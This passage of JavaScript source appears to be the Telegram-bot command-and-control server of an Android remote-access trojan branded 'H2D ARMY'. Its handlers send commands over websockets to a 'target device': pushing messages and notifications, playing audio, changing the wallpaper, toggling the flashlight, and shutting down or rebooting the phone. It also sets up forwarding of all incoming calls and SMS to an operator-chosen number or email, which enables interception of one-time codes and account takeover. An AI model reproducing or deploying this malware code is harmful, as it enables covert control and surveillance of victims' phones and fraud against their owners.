            '💬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙩𝙝𝙖𝙩 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙖𝙥𝙥𝙚𝙖𝙧 𝙤𝙣 𝙩𝙝𝙚 𝙩𝙖𝙧𝙜𝙚𝙩 𝙙𝙚𝙫𝙞𝙘𝙚:',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'show_notification') {
        appBot.sendMessage(id, 
            '🔔 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙖𝙥𝙥𝙚𝙖𝙧 𝙖𝙨 𝙣𝙤𝙩𝙞𝙛𝙞𝙘𝙖𝙩𝙞𝙤𝙣:',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'play_audio') {
        appBot.sendMessage(id, 
            '🎵 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙖𝙪𝙙𝙞𝙤 𝙡𝙞𝙣𝙠 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙥𝙡𝙖𝙮:\n\n' +
            '• 𝙎𝙪𝙥𝙥𝙤𝙧𝙩𝙚𝙙 𝙛𝙤𝙧𝙢𝙖𝙩𝙨:\n' +
            '  - 𝙔𝙤𝙪𝙏𝙪𝙗𝙚 𝙐𝙍𝙇𝙨\n' +
            '  - 𝘿𝙞𝙧𝙚𝙘𝙩 𝙖𝙪𝙙𝙞𝙤 𝙡𝙞𝙣𝙠𝙨 (.mp3, .m4a, .wav)\n' +
            '  - 𝙎𝙤𝙪𝙣𝙙𝘾𝙡𝙤𝙪𝙙 𝙡𝙞𝙣𝙠𝙨',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'change_wallpaper') {
        currentUuid = uuid;
        appBot.sendMessage(id, 
            '🖼️ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙚𝙣𝙙 𝙩𝙝𝙚 𝙥𝙝𝙤𝙩𝙤 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙨𝙚𝙩 𝙖𝙨 𝙬𝙖𝙡𝙡𝙥𝙖𝙥𝙚𝙧:\n\n' +
            '• 𝙎𝙚𝙣𝙙 𝙖𝙣 𝙞𝙢𝙖𝙜𝙚 𝙖𝙨 𝙖 𝙥𝙝𝙤𝙩𝙤 (𝙣𝙤𝙩 𝙖 𝙛𝙞𝙡𝙚)\n' +
            '• 𝙏𝙝𝙚 𝙞𝙢𝙖𝙜𝙚 𝙬𝙞𝙡𝙡 𝙗𝙚 𝙨𝙚𝙩 𝙖𝙨 𝙗𝙤𝙩𝙝 𝙡𝙤𝙘𝙠 𝙨𝙘𝙧𝙚𝙚𝙣 𝙖𝙣𝙙 𝙝𝙤𝙢𝙚 𝙨𝙘𝙧𝙚𝙚𝙣 𝙬𝙖𝙡𝙡𝙥𝙖𝙥𝙚𝙧',
            {parse_mode: "HTML"}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'forward_call') {
        currentUuid = uuid;
        appBot.sendMessage(id, 
            '📞 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙊𝙍𝙒𝘼𝙍𝘿 𝘾𝘼𝙇𝙇 𝙎𝙀𝙏𝙐𝙋\n\n' +
            '• 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙥𝙝𝙤𝙣𝙚 𝙣𝙪𝙢𝙗𝙚𝙧 𝙩𝙤 𝙛𝙤𝙧𝙬𝙖𝙧𝙙 𝙖𝙡𝙡 𝙞𝙣𝙘𝙤𝙢𝙞𝙣𝙜 𝙘𝙖𝙡𝙡𝙨 𝙩𝙤:\n\n' +
            '• 𝙁𝙤𝙧𝙢𝙖𝙩: +1234567890 𝙤𝙧 1234567890\n' +
            '• 𝙏𝙤 𝙙𝙞𝙨𝙖𝙗𝙡𝙚 𝙘𝙖𝙡𝙡 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙞𝙣𝙜, 𝙚𝙣𝙩𝙚𝙧: 𝙤𝙛𝙛',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'forward_sms') {
        currentUuid = uuid;
        appBot.sendMessage(id, 
            '💬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙊𝙍𝙒𝘼𝙍𝘿 𝙎𝙈𝙎 𝙎𝙀𝙏𝙐𝙋\n\n' +
            '• 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙥𝙝𝙤𝙣𝙚 𝙣𝙪𝙢𝙗𝙚𝙧 𝙤𝙧 𝙚𝙢𝙖𝙞𝙡 𝙩𝙤 𝙛𝙤𝙧𝙬𝙖𝙧𝙙 𝙖𝙡𝙡 𝙞𝙣𝙘𝙤𝙢𝙞𝙣𝙜 𝙎𝙈𝙎 𝙩𝙤:\n\n' +
            '• 𝙁𝙤𝙧 𝙥𝙝𝙤𝙣𝙚: +1234567890\n' +
            '• 𝙁𝙤𝙧 𝙚𝙢𝙖𝙞𝙡: email@example.com\n' +
            '• 𝙏𝙤 𝙙𝙞𝙨𝙖𝙗𝙡𝙚 𝙎𝙈𝙎 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙞𝙣𝙜, 𝙚𝙣𝙩𝙚𝙧: 𝙤𝙛𝙛',
            {reply_markup: {force_reply: true}}
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'flash_on') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('flash_on');
                const clientData = appClients.get(uuid);
                if (clientData) {
                    clientData.flashStatus = 'on';
                }
            }
        });
        appBot.sendMessage(id, '🔦 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙏𝙪𝙧𝙣𝙞𝙣𝙜 𝙛𝙡𝙖𝙨𝙝 𝙊𝙉...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'flash_off') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('flash_off');
                const clientData = appClients.get(uuid);
                if (clientData) {
                    clientData.flashStatus = 'off';
                }
            }
        });
        appBot.sendMessage(id, '🚫 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙏𝙪𝙧𝙣𝙞𝙣𝙜 𝙛𝙡𝙖𝙨𝙝 𝙊𝙁𝙁...', {parse_mode: "HTML"});
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'shutdown') {
        appBot.sendMessage(id, 
            '⚠️ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘼𝙍𝙀 𝙔𝙊𝙐 𝙎𝙐𝙍𝙀?\n\n' +
            '🔴 𝙏𝙝𝙞𝙨 𝙬𝙞𝙡𝙡 𝙎𝙃𝙐𝙏 𝘿𝙊𝙒𝙉 𝙩𝙝𝙚 𝙙𝙚𝙫𝙞𝙘𝙚!\n\n' +
            '• 𝘿𝙚𝙫𝙞𝙘𝙚: ' + appClients.get(uuid).model,
            {
                parse_mode: "HTML",
                reply_markup: {
                    inline_keyboard: [
                        [
                            {text: '✅ 𝙔𝙚𝙨, 𝙎𝙝𝙪𝙩 𝘿𝙤𝙬𝙣', callback_data: `confirm_shutdown:${uuid}`},
                            {text: '❌ 𝘾𝙖𝙣𝙘𝙚𝙡', callback_data: `cancel:${uuid}`}
                        ]
                    ]
                }
            }
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'reboot') {
        appBot.sendMessage(id, 
            '⚠️ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘼𝙍𝙀 𝙔𝙊𝙐 𝙎𝙐𝙍𝙀?\n\n' +
            '🔄 𝙏𝙝𝙞𝙨 𝙬𝙞𝙡𝙡 𝙍𝙀𝘽𝙊𝙊𝙏 𝙩𝙝𝙚 𝙙𝙚𝙫𝙞𝙘𝙚!\n\n' +
            '• 𝘿𝙚𝙫𝙞𝙘𝙚: ' + appClients.get(uuid).model,
            {
                parse_mode: "HTML",
                reply_markup: {
                    inline_keyboard: [
                        [
                            {text: '✅ 𝙔𝙚𝙨, 𝙍𝙚𝙗𝙤𝙤𝙩', callback_data: `confirm_reboot:${uuid}`},
                            {text: '❌ 𝘾𝙖𝙣𝙘𝙚𝙡', callback_data: `cancel:${uuid}`}
                        ]
                    ]
                }
            }
        );
        appBot.deleteMessage(id, msg.message_id);
    }
    else if (command == 'confirm_shutdown') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('shutdown');
            }
        });
        appBot.sendMessage(id, 
            '🔴 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙃𝙐𝙏𝙏𝙄𝙉𝙂 𝘿𝙊𝙒𝙉...\n\n' +
            '• 𝘿𝙚𝙫𝙞𝙘𝙚: ' + appClients.get(uuid).model + '\n' +
            '• 𝙏𝙝𝙚 𝙙𝙚𝙫𝙞𝙘𝙚 𝙬𝙞𝙡𝙡 𝙥𝙤𝙬𝙚𝙧 𝙤𝙛𝙛 𝙨𝙝𝙤𝙧𝙩𝙡𝙮\n' +
            '• 𝘼𝙥𝙥 𝙬𝙞𝙡𝙡 𝙖𝙪𝙩𝙤𝙢𝙖𝙩𝙞𝙘𝙖𝙡𝙡𝙮 𝙧𝙚𝙘𝙤𝙣𝙣𝙚𝙘𝙩 𝙬𝙝𝙚𝙣 𝙙𝙚𝙫𝙞𝙘𝙚 𝙧𝙚𝙨𝙩𝙖𝙧𝙩𝙨',
            {parse_mode: "HTML"}
        );
    }
    else if (command == 'confirm_reboot') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('reboot');
            }
        });
        appBot.sendMessage(id, 
            '🔄 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙍𝙀𝘽𝙊𝙊𝙏𝙄𝙉𝙂...\n\n' +
            '• 𝘿𝙚𝙫𝙞𝙘𝙚: ' + appClients.get(uuid).model + '\n' +
            '• 𝙏𝙝𝙚 𝙙𝙚𝙫𝙞𝙘𝙚 𝙬𝙞𝙡𝙡 𝙧𝙚𝙨𝙩𝙖𝙧𝙩 𝙨𝙝𝙤𝙧𝙩𝙡𝙮\n' +
            '• 𝘼𝙥𝙥 𝙬𝙞𝙡𝙡 𝙖𝙪𝙩𝙤𝙢𝙖𝙩𝙞𝙘𝙖𝙡𝙡𝙮 𝙧𝙚𝙘𝙤𝙣𝙣𝙚𝙘𝙩 𝙬𝙝𝙚𝙣 𝙙𝙚𝙫𝙞𝙘𝙚 𝙗𝙤𝙤𝙩𝙨',
            {parse_mode: "HTML"}
        );
    }
    else if (command == 'cancel') {
        appBot.sendMessage(id, '❌ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘼𝙘𝙩𝙞𝙤𝙣 𝙘𝙖𝙣𝙘𝙚𝙡𝙡𝙚𝙙', {parse_mode: "HTML"});
    }
})

appBot.on('polling_error', (error) => {
    console.log('Telegram bot error:', error);
});

const PORT = process.env.PORT || 3000;
appServer.listen(PORT, () => {
    console.log(`🔥 H2D ARMY Server running on port ${PORT}`);
    console.log(`🚀 Bot is live and ready for connections`);
});